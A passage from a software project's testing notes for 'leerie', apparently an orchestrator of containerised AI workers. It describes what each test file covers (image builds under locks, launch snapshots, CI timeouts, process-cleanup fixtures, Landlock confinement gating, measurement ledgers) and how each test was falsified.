  launcher's own `build_repo_image` runs on the host's BuildKit: the image
  is the base plus two layers, the last only the stage's 3 MB addition.
- `tests/test_image_steps_run_once.py` (11 functions) — a host-wide image
  step runs once, under a lock of its step and subject (DESIGN §6 *A
  host-wide image step runs once, under a lock of its step and subject*;
  the operator's live 0.44.0 launches: five
  launches on one checkout each exported the base to /tmp and loaded it at
  once). The launcher's own text, 5 launches at once against one stub
  image store kept in files: with no base, one base build and one frontend
  pull; on one checkout, one copy of the base (through the build
  directory's file, nothing in `TMPDIR`), one pull and one repository build, every launch ending with
  the image's digest and one warning of a shared content store; on five
  checkouts, one copy and one pull. `leerie_lock`: a second taker waits for
  the first's release and says so once; a launch SIGKILLed while holding it
  frees it within seconds though a child it started still runs, and leaves
  no ready file. Falsified live (2026-11-03), each restored: the lock
  dropped from the base build (more than one build), from the per-repo host steps (5
  loads on five checkouts), the checkout's lock dropped, the holder's
  liveness check removed. The streamed copy's own test in
  `tests/test_build_repo_image.py` was replaced on 2026-11-09 by the
  through-a-file copy's (above, *The local per-repo image surface*):
  `save | load` lost the archive's tail on the operator's 0.55.2 launches.
- `tests/test_old_images_reaped.py::test_a_slow_base_copy_removal_holds_no_lock_another_launch_waits_on`
  (#782: on 0.113.132 one `nerdctl image rm` of an older base copy waited
  11 minutes on containerd's synchronous garbage collection under
  `image.lock` and the repository image's lock, and four launches waited
  behind it) — removing older versions' images holds no lock another launch
  waits on (DESIGN §6 *A host-wide image step runs once, under a lock of its
  step and subject*). The launcher's own repository block, launch A's
  removal of `leerie:0.0.1` held open by the stub: while it waits, neither
  `image.lock` nor `image-builds/<key>.lock` is held, and launch B of the
  same repository runs to the image's digest with no wait, keeping 0.0.1
  (A holds it) and removing 0.0.2; once A's removal returns A finishes and
  every older copy is gone. Falsified 2026-12-06 with origin/main's
  launcher (the reap under both locks): both locks held, the test red; and
  with the reaper's lookup under the hold dropped, A logs B's removal of
  0.0.2 as "kept … a container still uses", the test red. The
  same change repaired the file's four repository-block tests, red on
  origin/main `efabe7d50`: the stub's `image rm` read an unset `found` under
  `set -u` when `leerie_export_end` removed the export, and two tests
  counted that export removal as the reaper's (`_reaper_rms`).
- `tests/test_build_export_outlives_lease.py` (6 functions) — a build's
  result is an image the moment BuildKit writes it, so its export outlives
  BuildKit's hour (DESIGN §6, same name; #728: a resume's repository build
  died at "sending tarball" 3,799 s in, on its own manifest). Against a
  stub BuildKit whose streamed exporters fail with #728's error past 3,600
  s while the image exporter records at once: a repository image (both
  builds) and leerie's base whose exports take 3,800 s are built, the
  result pulled into and tagged in `leerie` (the base also kept under its tag
  in `default`, where BuildKit wrote it: #874) and every export name
  removed; the
  sweep removes a dead launch's `leerie-export/…` and keeps one whose lock
  a live holder has, and with no host directory removes none;
  `leerie_export_take` refuses a layout larger than the disk, naming both
  sizes, and a layout that fits once but not twice (archive and layout
  share the disk). On origin/main 4 of the first 5 fail (the converse
  no-host-directory case passes). Falsified (2026-12-05), each restored:
  the builds' `-o type=image,unpack=false` made `type=docker` (both lease
  cases fail with #728's error); the sweep's `try` lock ignored (the live
  export is removed).
- `tests/test_image_move_costs_missing_layers.py` (8 functions) — moving an
  image between namespaces costs the layers that namespace lacks (DESIGN §6
  *Moving an image between namespaces costs the layers that namespace
  lacks*; #928). Against the real `leerie_export_take`/`leerie_image_move`
  and the real stand-in, with nerdctl stubbed as containerd's pull when the
  store holds every blob (one real HEAD to the stand-in): a build's result is
  tagged in `leerie` from a pull of its digest after the worker's namespace
  is labeled shareable, the stand-in answering 200 with the descriptor read
  there, with no `save`, no `load` and nothing left on disk; a result larger
  than the disk still moves; a failed pull stops with nerdctl's message, no
  tag, the pulled name removed; `leerie` is never a source; on rootless
  containerd the stand-in starts through `containerd-rootless-setuptool.sh
  nsenter --`, and one that cannot start stops the move with its own
  error; the stand-in answers only the manifest's HEAD (404 for its
  GET, a blob, another digest, `/v2/`); it ends within a second of a
  SIGKILLed launch.
- `tests/test_base_kept_where_buildkit_reads.py` (1 function) — leerie's
  base is written into BuildKit's namespace once, by its own build (DESIGN
  §6 *The base a repository's build reads is where BuildKit reads it, with
  the base's id, or the launch stops*; #874: a new version's first launch
  spent 7.4 minutes copying the 2.4 GB base back into `default` after the
  base build had removed BuildKit's own record of it). The real base-build
  block, then the real `ensure_base_in_worker_ns`, against a stub
  `nerdctl` holding an image store per namespace (`<ns> <name> <id>`): the
  base ends in `default` and `leerie` with the base's id, no export name
  left, no `save` and no `load` (the export moves into `leerie` by one pull
  of its digest, #928) and no copy announced. Falsified (2026-12-08), restored: the
  base block's `leerie_export_keep` call removed (the test fails).
- `tests/test_command_line_refused_before_images.py` (6 functions, 7
  cases) — a command line is refused before any image step (DESIGN §6 *A
  command line is refused before any image step*; the live `leerie
  promptresume <run-id> …`). The real launcher against a stub `nerdctl`:
  a garbled verb and a bad `--max-workers` end with the parser's message
  and status 2, no nerdctl command that builds, copies, inspects or runs
  an image, and no run (2); an accepted line still runs. Run, not read:
  `check_command_line` and `main` share `_parse_command_line` and
  `_leerie_arg_parser`; under `python3 -I -S` in an empty directory and
  HOME it spawns nothing, writes nothing and answers in under 5 s.
  Falsified live (2026-11-03): the launcher's `exit` on the check's
  status removed (the stub container ran). The check compiles a content
  once (review round 39, execution E4), on the launcher's own check
  program extracted verbatim:
  `test_the_check_runs_the_kept_code_object_of_its_source` swaps the
  entry kept under the source's key for another module's code object and
  the check answers with that module's status, so it runs the kept code;
  an edited source is a new entry with its own answer, and a broken entry
  is compiled again. `test_the_check_keeps_four_code_objects`: six
  contents leave four entries, the current one among them. Falsified
  (2026-11-04): a compile forced on every run fails the first, and only
  it.
- `tests/test_launch_runs_its_own_code.py` (3 test functions) — a launch
  runs only the leerie code it started with (DESIGN §6 *A launch runs only
  the leerie code it started with*; the 2026-11-03 upgrade under five
  running 0.43.0 runs). The launcher's own snapshot and staging spans and
  real `_run_argv`, against a fake `nerdctl` that, while "running", has
  the test replace the install's `landlock_exec.py` and then reads the
  shim through its `/opt/leerie-image` mount: it reads the old shim, from
  a copy under `~/.cache/leerie`, removed at exit. An install that changed
  version stops the launch before any container; the bring-back sources
  the launch's copy of `host-finalize.sh`. Falsified (2026-11-04), each
  failing its own test: `$LEERIE_REPO` mounted again, the version check
  dropped, the install's `host-finalize.sh` sourced.
  `tests/test_launcher_env_forwarding.py` and
  `tests/test_launcher_state_mount.py` stub `_code_dir`;
  `tests/test_run_repo_bring_back.py`'s launcher harnesses pass it.
- `tests/test_host_finalize_runs_its_own_code.py` (2 test functions) —
  `host-finalize.sh` runs the leerie code it was sourced from (review
  round 40, execution F1). test_host_finalize_rebase's harness, with the
  file sourced from a "snapshot" directory and `LEERIE_REPO` naming a
  different "install": the rebaser seam and `host_apply_captured_deps`
  are each given the snapshot's `orchestrator/leerie.py`, and the install's
  appears in neither. Falsified (2026-11-04): the two arguments back on
  `$LEERIE_REPO` fail both.
- `tests/test_launch_snapshot_is_one_commit.py` (9 test functions, 14
  cases) — the
  snapshot is one state of the install, and `LEERIE_COMMIT` names it
  (review round 39, execution E2 and E3). The launcher's snapshot span,
  verbatim: a clean checkout gives its commit's tree and short sha; a
  contributor's edit and a new prompt run, `LEERIE_COMMIT` is
  `<short>-dirty.<12 hex>`, `git archive <tree>` reproduces the snapshot,
  and nothing is staged; a non-git install is copied with an empty commit;
  a non-git install changed under the copy stops the launch; 25 snapshots
  while `git checkout` flips the install between two same-version commits:
  every accepted one is whole, one commit's and equal to the code its
  `LEERIE_COMMIT` names, and every other one stopped with its reason.
  Each launch is judged on its own: no launch has to win the race (a slow
  CI runner had all 25 stopped, py3.10, PR #335; issue 6d). That accepted
  snapshots are taken while the install is rewritten is pinned without a
  race (4 cases): a stand-in `git` runs the flip loop during exactly one of
  a clean checkout's four git commands, ending it on A after at least one
  rewrite, and the launch is accepted, whole and named by its
  `LEERIE_COMMIT` (B's commit at the short name and the archive).
  Falsified (2026-11-12), one change at a time: `git archive HEAD` in place
  of the commit read first fails pinned cases 2, 3 and 4 and the flipping
  test; a launcher that stops every git checkout's snapshot passes the
  flipping test and fails all 4 pinned cases; the working tree copied with
  `cp -pR` fails the flipping test and pinned cases 2 and 4. Under load (one
  CPU at a 40% quota with three CPU hogs in the cgroup), 20 runs of the
  5 race cases all passed.
  Falsified (2026-11-04), one change at a time: a git checkout copied
  with `cp -pR` instead of archived fails the flipping test; edits
  recorded as the bare commit fail the edits test; the non-git copy left
  uncompared fails the changed-under-copy test. Review round 40: a
  checkout git refuses to read (`GIT_TEST_ASSUME_DIFFERENT_OWNER=1`, git's
  own hook for its ownership check) is copied with git's reason logged, no
  commit recorded and no "launch again" (execution F3); and a SIGINT or
  SIGTERM to the launch's process group, or a SIGKILL, while a stand-in
  `git` holds the snapshot in `add` leaves nothing in `~/.cache/leerie`
  once the EXIT trap or the next launch's `_sweep_stale_stages` has run
  (execution F2, isolation F2; 3 cases). Falsified (2026-11-04): the
  private index back in `~/.cache/leerie/idx-<pid>-*` fails the 3 signal
  cases; the old stop on an unreadable checkout fails the git case.
  `tests/test_leerie_commit.py`'s
  two launcher pins run the span (a git install: the short sha; no git:
  empty, status 0).
- `tests/test_capture_validation.py` — E2's proof turned around: the schema,
  `_capture_problems`, `_record_capture`, `_merge_capture_into_config`,
  `apply_captured_deps` and the launcher's apt layer (no glob expansion
  either) each refuse the hostile capture; nothing in a run's exit or fetch
  applies a capture, and `config --apply-capture <run>` applies one with a
  diff. (The generator's dependency layer, and with it A2's committed-tree
  reads, went with the dependency bake on 2026-11-12.)
- `tests/committed_tree.py` — the harnesses that write a lockfile into a
  test checkout commit it first, since the generator reads `HEAD`.
- Review round 29 (execution H1, L3, L4).
  `tests/test_worker_root_view.py::test_localhost_resolves_and_answers_in_the_worker_view`
  (isolated; runs in the container): a worker root with no `/etc/hosts`
  (as no image snapshot has one), `getent hosts localhost` succeeds in the
  view and a server bound to `localhost` answers a client that dials it by
  name, the worker root's own copied python. Falsified in the container
  (rootless): with the view's `/etc` taken whole from the worker root
  again, it fails. `test_what_a_repository_installs_in_home_is_named` and
  `test_the_entry_stops_a_run_whose_worker_root_installs_in_home`: what a
  worker root holds beneath `/home/leerie` that the container's lacks is
  named (the base's own entries and a linked `home` are not), and the entry
  stops naming it and the fix. `tests/test_capture_validation.py::test_apply_refuses_a_merge_into_a_value_that_already_fails`
  (2 cases: barnacle's key names in `setup_packages`, a shell word there;
  since 2026-11-12 an earlier `language_installs` is not read and refuses
  nothing): a valid capture is refused, naming the entry, and nothing is
  written. Falsified on the host: with the two checks removed, the entry
  test and the cases fail.

## A done task stays done unless its recorded tests regress

`tests/test_settled_bar.py` (DESIGN §8 *Done is a fixed bar per task*): real git
repositories and the real runner in the held-out sandbox, with only `claude_p`
stubbed (and, where real `_run_phases` is driven, the phases around the gate).
Its `Workers` stub raises on any worker but the writer and the scope judge, which
is what pins that nothing else is asked; when the bar holds it records that no
worker at all was asked (`calls == []`). It covers the 396c84e3 shape, the
673a0cc6 shape, a bar whose control alone regressed (what the REST-GET replay
turns on), an unmerged fix, a reworded task, an edited or unreadable report, old
state, and a one-off flake.

The bar runs first (#1043). `test_a_held_bar_ends_the_run_before_the_registry_audit_or_any_set`
drives real `_run_phases` from a state with no acceptance record, audit or
registry: a holding bar ends the run `no_work` with no worker asked, no
`defect_scope`, `artifact_registry` or `scope_reading` recorded and no
`acceptance/` directory. `test_a_bar_that_does_not_hold_leaves_the_audit_and_sets_as_they_were`
drives the same path with a regressed bar: the bar runs before the audit,
the registry and the writers run, and the regressed set is indexed past the
five fresh ones (`[1, 6]`). `tests/test_settled_change.py::test_a_merged_done_change_ends_the_next_run_no_work_before_planning`
pins the landed-change shape of the issue's run the same way. Falsified: with
`orchestrator/leerie.py` from origin/main these and
`test_a_held_bar_writes_no_set_and_asks_no_worker` fail (4 of 4); with the
early step in `_run_phases` turned off, 3 fail; with
`phase_acceptance_write`'s holding-bar return turned off, 3 fail.

## A test of one gate pins every other gate its path takes (CI, 2026-11-04)

`tests/test_blt_semaphore.py::test_raising_the_cap_raises_the_peak` failed on
every GitHub leg that finished (run 41777003910: py3.11 and py3.12, `cap=4
peaked at 1`) and passed on every developer host. The measurement it drives
(`_measure_axes`, a `tests` axis) holds two gates, not one: `blt_parallel`
(`_blt_slot`), its subject, and a host build slot (`_build_class_slot`), whose
count with no measured peak was `(MemAvailable - 4 GiB) // 6.3 GiB`
(then `_build_sem_slots`, `_WORKER_BUILD_PEAK_BYTES`) — one slot on any host with
under about 16.6 GiB available, which a 16 GB runner is. There the host gate
serialised the six measurements whatever `blt_parallel` said; on a 56 GiB
host it gives 8 slots and never binds. The code is right (one 6.3 GiB build
at a time is what that host can hold); the test measured a host fact.
`_peak_under` now pins the host gate wide (`blt_peak.slots` = the number of
measurements, read before memory), drops `LEERIE_HOST_DIR` so the slot files
live under the test's own state root, and pins `_mem_available_bytes` to a
14.5 GiB host, so removing the slot pin fails on every host, not only a small
one. Falsified: with only the memory pin added the test fails here as on CI
(`1 failed, 6 passed`); with the slot pin reverted it fails again; with both
it passes, serial and under `-n 4`. Since #504 the host gate is one budget
(`MemTotal - 4 GiB`) each build claims its peak of, so the pins are a 1-byte
measured peak and `_mem_total_bytes` pinned to a 16 GiB host: removing the
peak pin makes each claim 6.3 GiB of a 12 GiB budget, one at a time.

## CI time: collection that re-split leerie.py, xdist and a per-test bound (2026-11-04)

No PR's test job finished after #296/#297: the last green run (40607416970)
took about 15 min, and run 41777003910 took 69 min (py3.12), 83 min (py3.11)
and over 120 (py3.10, cancelled at 96%). The per-leg time from the step's
start to its first test was 2.8, 29.1 and 48.5 min. That was collection:
`tests/test_needs_human_sources_render.py` derives its parameters at import
with one `ast.get_source_segment` per function of leerie.py, and that call
re-splits its whole source each time — on Python 3.10 and 3.11 a pure-Python
loop over every character. Measured on 3.11 against this tree: 0.91 s a call,
about 1,570 s for the module's 1,729 functions; split once, 0.07 s.
`tests/conftest.py::source_segments` is `ast.get_source_segment` with the
source split once; `tests/test_source_segments.py` pins it equal to the stdlib
on every node of a synthetic source holding each line-break shape `ast` and
`str.splitlines` disagree on, and on three functions of leerie.py, and fails
any file under `tests/` that calls `get_source_segment` itself (the two other
callers, `test_conformer_schema_shrink.py` and `test_phase_overlap_judge.py`,
moved too).

The workflow now runs `pytest -n 4 --timeout=600` with `pytest-xdist` and
`pytest-timeout` installed, and `timeout-minutes` is back to 60.
`tests/test_ci_test_workflow.py` pins the run line's `-n 4` and `--timeout`,
that each flag's plugin is in the install line, and that the per-test bound is
below the job's — then runs the line's own options against a one-test
directory where both plugins are installed, since an option no installed
plugin owns is a usage error that fails the job before any test. Neither
option is in `pytest.ini`: under `--strict-config` a plugin's option is an
error where the plugin is missing. A test that sets its own `SIGALRM`
(`tests/test_orchestrate_cleanup_bound.py`'s backstop) disarms
pytest-timeout's timer for its own duration only; the next test re-arms it.

Two suite-wide autouse fixtures in `tests/conftest.py` came with the per-test
bound, both measured on the first full local run under `--timeout=600`:

- `_no_process_outlives_its_test`. The bound ends a hung test by raising
  inside it, and `subprocess.run` then kills only its direct child: a run
  killed mid-test had already left the launcher's relay pipeline (`bash -c`
  over `_log.sh`, its `bash` subshells, `terminal-text.py`) reparented to
  init for hours. Neither parent nor process group is a handle on those
  (`_build_job` gives a build a group of its own), so every test sets
  `PYTEST_LEERIE_TEST_ID` to its own value, which every child inherits, and
  teardown SIGKILLs every process of the user's whose environment carries it
  (`processes_marked`, `kill_marked`; about 37 ms a test with 778 processes
  on the host). `tests/test_no_process_outlives_its_test.py` times a test
  out for real in an inner pytest whose shell started one grandchild in the
  test's session and one under `setsid`: with the fixture both are gone;
  without it both are alive (its anti-vacuity case).

  Inheritance alone left a blind spot (issue 20, 2026-11-10): a `Popen`
  given its own `env` starts a child without the marker. Over a hundred test
  files hand a harness a fresh `env={"PATH": "/usr/bin:/bin", ...}`, and
  `tests/test_buildkit_isolation.py::test_a_signal_during_the_build_leaves_no_build_directory`
  is one: when it fails mid-build its `finally` kills only the launcher's
  session group, while the stub `nerdctl build` runs in a group of its own
  (`_build_job`) blocked on `read -r _ < "$FIFO"`, which nothing opens for
  writing once the test has failed. Reproduced with a failing assertion
  after the build started: four processes (the job subshell, the stub
  blocked on the FIFO, the relay and `terminal-text.py`) reparented to
  init, none carrying the marker; seen on a dev host 15 h and 1.6 h old. The
  fixture now wraps `subprocess.Popen.__init__` for the test's duration: an
  explicit `env` (keyword or positional, str or bytes keys) gets the marker
  added to a copy (`with_marker`; a marker the caller set itself is kept),
  which covers `subprocess.run`, `check_output` and asyncio's subprocesses,
  since all start through it. The same failing reproduction then leaves
  none. `test_a_failed_test_with_a_fresh_env_leaves_no_process` runs that
  shape -- a fresh `env`, a session of its own, a reader blocked on a FIFO,
  a failed assertion -- in an inner pytest; without the wrapper the reader
  stays (falsified 2026-11-10), and
  `test_without_the_fixture_the_fifo_reader_stays` is its anti-vacuity
  case. What still escapes is a process started past `Popen` with an
  environment of its own: `env -i` inside a shell, `os.execve`, or
  `os.posix_spawn` with `env=`. Linux only, both
  sides: `processes_marked` reads `/proc/<pid>/environ`, so it returns
  nothing where there is no `/proc` (a macOS dev host reads as "nothing
  left behind", as it did before the scan existed) and its test file is
  skipped off Linux, since `setsid` -- the arm a process-group kill would
  miss -- is not in base macOS. Shipped without those guards, the bare
  `os.listdir("/proc")` raised `FileNotFoundError` inside the autouse
  teardown and so errored the teardown of every test on macOS.

  A spawn is asynchronous in a way the pidfile does not cover, and the
  test polls for that: `echo $!` reports the pid when `fork` returns and
  `/proc/<pid>/stat` exists from that instant, but `/proc/<pid>/environ`
  carries the marker only once `exec` has installed the new environment,
  so a single scan in between sees a live, markerless process. That made
  this test CI-flaky rather than wrong -- `assert {218511, 218512} <=
  {218511}` on test (3.12) of run 42238184378 while (3.10) and (3.11) of
  the same commit passed. Measured in an ubuntu:24.04 CI-parity container:
  94 of 400 spawns (~24%) had at least one pid whose environ was not yet
  readable at the instant the pidfile held both, and the failure
  reproduces on a pristine main at 1 in 12 runs of the test, so it
  predates the branch that surfaced it. `_marked()` polls
  `processes_marked` until every pid is visible (10 s bound, 20 ms step),
  which keeps the assertion exactly as strong -- both pids must still be
  found THROUGH THEIR ENVIRONMENT, the property the test exists for --
  instead of weakening it to one pid or sleeping a guessed interval.
  Falsified: 0 failures in 25 container runs with the helper, against the
  1-in-12 above without it. `kill_marked` needs no such change: it already
  rescans for five rounds, for a fork between a scan and its kill.
- **`needs_landlock` + `skip_without_landlock` (one owner,
  `tests/conftest.py`).** The kernel's Landlock ABI, read once at collection
  through the shim's own `abi()`. A test whose SUBJECT is the confinement
  carries **both** marks; they are inert on CI (ubuntu-latest reports
  ABI >= 3 and runs every one of them for real -- measured on the 0.44.7
  run: zero "no Landlock ABI 3" skips in 14,078 passes, the 135
  Landlock-area skips there being the unprivileged-userns gate,
  `setgroups: EACCES`, which is a different thing).
  The marker's definition was copied in five files; those five now import
  the pair from conftest. The consolidation is **partial on purpose**: the
  modules that gate a whole file on the kernel
  (`tests/test_worker_confinement.py`, `tests/test_tree_git_is_addressed.py`
  and their importers, `tests/test_user_scripts_on_path.py`,
  `tests/test_held_out_path_taken_is_not_a_refusal.py`, and the two
  remaining `_HAS_LANDLOCK` sites in
  `tests/test_confinement_refusal_stops_the_run.py`) still carry their own
  `_abi()` loader and skipif, so they skip on a host without Landlock and
  are not handed to a container. Migrating them is follow-up work, not
  something this change did.

  **Two marks, never one wrapping the other.**
  `pytest.mark.needs_landlock(pytest.mark.skipif(...))` reads as composition
  but is not: the skipif becomes an *argument* of the named mark, no skip is
  applied, and every confined test runs against a kernel that cannot confine
  (measured: 15 such failures, where the same files had been clean). The
  named mark is what the container runner looks for -- a bare skipif mark is
  named `skipif`, so a name lookup finds nothing -- and the skipif is what
  stops a test this host can neither run nor hand to a container.
  `tests/test_landlock_gate_wiring.py` guards both halves, mirroring
  `tests/test_jq_gate_wiring.py`: it fails if any `needs_landlock` test
  lacks a skip, and pins that the antipattern really is silent.

  **Where the host has no Landlock, the test runs where leerie runs.** With
  `LEERIE_TEST_CONTAINER_IMAGE` naming a leerie image and `nerdctl` on PATH,
  conftest's `pytest_collection_modifyitems` replaces the item's `setup` so
  the test is re-run inside that container and its verdict becomes the
  test's. Replacing `setup`, not hooking the call, is deliberate: a fixture
  of such a test may itself need the kernel (the signals module's
  module-scoped `outside` reads `/proc/self/status` and raised
  `StopIteration` at setup, before any body ran), so no local fixture is
  built at all. The child's environment has the variable cleared and the
  container's ABI is 4, so the marker is inert there and nothing recurses.
  Measured: the 5 `test_bstar_confirm` cases that shell out to
  `python3 -m pytest` pass this way, and a bad image fails loudly rather
  than passing. pytest is not in the image (it is a runtime image), so the
  runner installs it per run -- about 5 s.
  Why a gate and not an emulation: Landlock is a Linux LSM with no macOS
  equivalent (`sandbox-exec` is deprecated by Apple, and its profiles do
  not express leerie's grants), so emulating it would make a confinement
  test pass on a kernel that cannot confine -- a green tick over the one
  guarantee the shim exists to provide. leerie runs in a Linux container,
  so the subject is always on Linux in production; where a dev host has no
  Landlock the reason says to set `LEERIE_TEST_CONTAINER_IMAGE` and run
  them where they run (the same opt-in `tests/test_work_read_only.py` and
  `tests/test_pinned_runtime_runs.py` use). On macOS the Colima VM reports
  ABI 4, so the real feature is reachable from a dev host.
  Sixty-six tests were failing for want of this gate; twelve files carry it.
  Twelve came first: the five in `tests/test_bstar_confirm.py` that drive a
  real confined measurement, the three in
  `tests/test_collect_subtrees_sh.py` whose integrator the payload refuses
  to run unconfined, two in
  `tests/test_confinement_refusal_stops_the_run.py` that the file's own
  `_HAS_LANDLOCK` already gated its other tests with, and three of the four
  in `tests/test_commands_keep_default_signals.py`, which read a signal mask
  out of `/proc/self/status` through the `outside` fixture (its `_report`
  raised `StopIteration` as a collection error instead of saying why).
  Deliberately three and not the module: the fourth derives the
  ignored-signal list from a fresh interpreter, reads no `/proc` and passes
  on a macOS host, so a module mark would have skipped a test that works.

  Twenty-seven more came from the next file-widening, all of them a confined
  install or measurement that a host without Landlock cannot run: twenty-one
  of the twenty-nine in `tests/test_own_commands_leave_tracked_files.py`
  (the other eight exercise the snapshot helpers and submodule handling and
  need no kernel, so they stay running), three in
  `tests/test_pm_script_runner.py`, and `TestMainWiring`'s three in
  `tests/test_repo_change_warn_default.py`, which drive the real `main()`
  through to a measurement. Every one of the twenty-seven failed with
  `ConfinementRefused` and passes on Linux; eighteen of them had been
  failing on macOS for some time, and three only started once
  `install_seccomp` was fixed to raise `OSError` — before that the shim
  tracebacked and the failure was swallowed, so those three had never
  exercised their subject there at all.
  `test_a_tracked_file_a_command_replaced_with_a_directory_is_put_back` is
  gated per case (`pytest.param(..., marks=...)`, as
  `tests/test_confined_terminal.py` gates its `isolate` parameter): only the
  `edited` case runs a confined command, and a whole-function mark would
  have skipped a passing one.

  Twenty-seven more, in `tests/test_acceptance_gate.py` (23 functions), came
  from the same `install_seccomp` fix and were found the same way: that file
  read 67 failed before the fix and 92 after, and a `comm` of the failing
  test IDs named the 27 exactly. Every one of them passes on Linux, where
  `prctl` exists and the fix is a no-op, so on macOS they had been reporting
  a verdict the shim never actually produced. The file's other 58 failures
  are a separate, pre-existing shape and are left visible.
- `_quiet_host_pressure`. The B* confirm gate waits up to
  `confirm_gate_wait_sec` (300 s) a confirm for the HOST's CPU pressure to
  fall below `confirm_psi_cpu_max`. Tests not about that gate inherited the
  host's load: `tests/test_clean_tree_gate.py`'s two acceptance-repair tests
  took 559 s and 600 s (the second cut by the bound) on a loaded host,
  against 39 s on a quieter one, and 45 s and 36 s with the fixture. A read
  of the default `/proc/pressure/cpu` is a quiet host (0.0) for a test that
  uses the `leerie` fixture; a named file is still parsed; the gate's own
  tests opt out with `@pytest.mark.real_host_pressure`.
  `tests/test_bstar_confirm.py::test_conftest_makes_the_default_read_a_quiet_host`
  pins it.
- `_no_tree_build_backoff` (#541). `_tree_build_with_backoff` waits
  `tree_build_backoff_sec` (30 s), then 60 s, between held-out tree-build
  attempts. Tests not about that spacing slept it:
  `tests/test_acceptance_tree_build_failure.py` went from 31.7 s to 184 s
  when it landed (#540). For a test that uses the `leerie` fixture the real
  function runs with no wait — the attempts, the teardown between them, the
  log lines and the error are unchanged; the spacing's own tests in
  `tests/test_acceptance_unmeasured_resume.py` opt out with
  `@pytest.mark.real_tree_build_backoff` and still wait the real 30 s and
  60 s. `tests/test_tree_build_backoff_in_tests.py` pins both sides.

## One measurement per change

`tests/test_one_measurement_per_change.py` (DESIGN §8 *What ships is what was
measured, once per change that can affect it*). Real git, a real pytest run
confined as a measurement is, only the worker stubbed. It counts what really
ran through a spy on `_run_streaming` that calls through. `CMD` is a prefix of
every narrowed command, so a whole run is asserted with `Run.ran_whole`, never a
substring: the first draft of these tests passed `CMD in c` on a narrowed run.
The ledger holds results per measured tree (#705): a rollback after a round
measured whole, then a measurement under another whole command (the memo misses,
as after a resume whose scoped selection grew), runs nothing, and a test file
added on top runs alone; both ran the whole command while the ledger kept one
tree per file. Its "nobody can scope" cases are each a path no watch can vouch
for (added, a runner's configuration, a deleted source): the `data.json` case
there, an *edit* of a file no test reads, was the contract #792 replaced, and is
now an added fixture.

`tests/test_unread_path_reach.py` (DESIGN §8 *A change's reach is never
guessed*, #792) extends that `Run`, watched as a measurement is: an edited
document nothing opened carries every result (`carried` names the tree it came
from, and nothing runs), beside a source edit it runs only that source's reach;
an edited `pytest.ini`, a data file a test opens, a file the install opens, a
file a build entry opens, a mode change, a deletion and a tree whose opens were
not recorded each run whole, and the recorded reads are asserted to hold the
opened path (`test_ledger_reads`), not only the outcome. The pieces are pinned
over real git: `_raw_diff_paths` (an edit, a mode change, a deletion, an
addition; the deletion alone in its `deleted` set, #1024), `_change_reach`'s
`unread` (only that path leaves unknown, a runner
configuration stays, an unreadable graph ignores it) and `_ledger_record`'s
join/replace/unknown rule. On origin/main 10 of its 14 fail (the four that pass
are the whole-run cases); with the `unread` skip in `_change_reach` undone, 3;
with an unreadable graph left to honour `unread`, 1.

`tests/test_deleted_test_case_reach.py` (DESIGN §8 *A deleted path's reach is
read on the tree that still holds it*, #1024) extends the same `Run` with a test
case present on the tree measured whole, then deleted: nothing runs and all
four other files are carried from that tree (`carried` names it); beside a
`leaf.py` edit only `tests/test_leaf.py` runs and three are carried. A deleted
case another test names by basename, one on a tree whose opens were not
recorded, and one deleted with a source each run whole. `_lone_deleted_cases`
is pinned over real git: of a lone case, a case another test names, a case
another test imports, a deleted source, a deleted data file and a path the
tree does not hold, only the lone case is kept; a case naming itself stays
lone; a test listing `tests/*.py` makes it reached. On origin/main 3 of its 6
fail (the two carry cases by assertion, the unit test because the function
does not exist there); the three whole-run controls pass. With `gone = set()`
in `_carried_selection`, 2 fail (the two carry cases).

`tests/test_comment_only_source_reach.py` (DESIGN §8 *A change to a source
file's comments alone, with nothing moved, reaches none of its importers when
the file's own tests agree*, #948) extends the same `Run` with `test_far`, which
imports `hub.py` only through `mid.py`. A round rewrites a comment of `hub.py`
on the lines it had. The round's near stage runs the hub's two direct tests,
then the closure runs nothing: `carried` names the tree measured whole for
`test_far` and the round's own tree for the two direct tests. Each of these
re-runs `test_far`: a comment that grows a line, a code change, a measurement
with no near stage, and a direct test that failed on the measured tree (made
to fail by a marker file outside the tree, so agreement is a pass on both
trees). Over the real graph, `_change_reach` keeps the full walk when only
one direct test agreed or when the change is not comment-only, and still
reaches a test that reads `hub.py` as text. `_comment_only_in_place` and
`_gap_place` are pinned over TypeScript and Python blobs (a rewritten doc
comment, an end-of-line comment, text after the last token, a grown line, a
widened inline comment, a docstring, a code change, the first two lines, no
grammar, and `\r\n` turned to `\n\r`, the same bytes in another order).
On origin/main 15 of its 19 fail: the real-path test by assertion, the
closure re-running `test_far`; the other 14 because the new names do not
exist there. The four controls pass. With the readers-only walk in
`_change_reach` undone, 4 fail; with `_carried_selection` passing no
`comment_only`, 1 fails (the real-path test); with agreement read from this
tree alone, 1 (the failed-on-the-measured-tree test); with `_gap_place`
counting breaks instead of reading them in order, 2.

`tests/test_near_tests_first.py` extends its `Run` (DESIGN §8 *A round's near
tests are measured first*, §9 *Discovery on a tree that may not ship*). A broken
test is really broken on disk, so B\*'s verdict comes from real reruns against a
real base worktree. The flaky case fails only while a marker file exists and the
capture spy removes it before the reruns, so B\* really sees a pass; it also
asserts the failure happened (the ledger holds it red), or it would prove
nothing. The final-loop case counts `run.runs` at each worker call and asserts
what ran between them, because every assertion over the whole list passes once a
later round runs the file. The re-drive case stubs `_ratchet_test_ids` and
`_redrive_new_failures`, since `RD.World` has no runner: it pins the wiring
(the controls named, the rollback, the control added), the rest being pinned on
real runs by the others.

`tests/test_merge_checks_run_first.py` (DESIGN §8 *A round's checks run
cheapest first*, issue #710) drives the real acceptance gate and the real
re-drive, built from `test_kept_rounds_keep_merge_checks_green.py`'s worlds, with
one slow pytest file as the closure and real merge-check scripts confirmed under
real B\*. It observes through pass-throughs of `_measure_blt` (which test runs
happened, by label) and `_ci_measure` (which check measurements happened), not
by stubbing either. The closure's cost is what the run recorded: the start is
measured for real, so `test_file_durations` holds the slow file's seconds; the
checks' is the baseline's (`base.wall_sec`, set as the baseline writes it) in
the acceptance case and a real final pass's in the re-drive case. The re-drive
group's own change is production code only (`src/a.ts`), whose reach nobody can
scope, so its closure is the whole suite, the slow file: that file is a test the
run added, which no re-drive round may change beyond its comments (DESIGN §8 *No
re-drive round changes a test the run added*); a group that changed it was
rolled back for that before any check ran (#1021). A cheap red
check rejects the round with no test run under its label and one measurement of
its commit; a check recorded dearer than the tests keeps its place when the
round worker's gate (#745) measured nothing of the commit (its measurement made
to raise), and decides first, its tests never run, when the gate measured it
(`test_a_check_its_gate_measured_decides_first_whatever_it_costs`); a re-drive
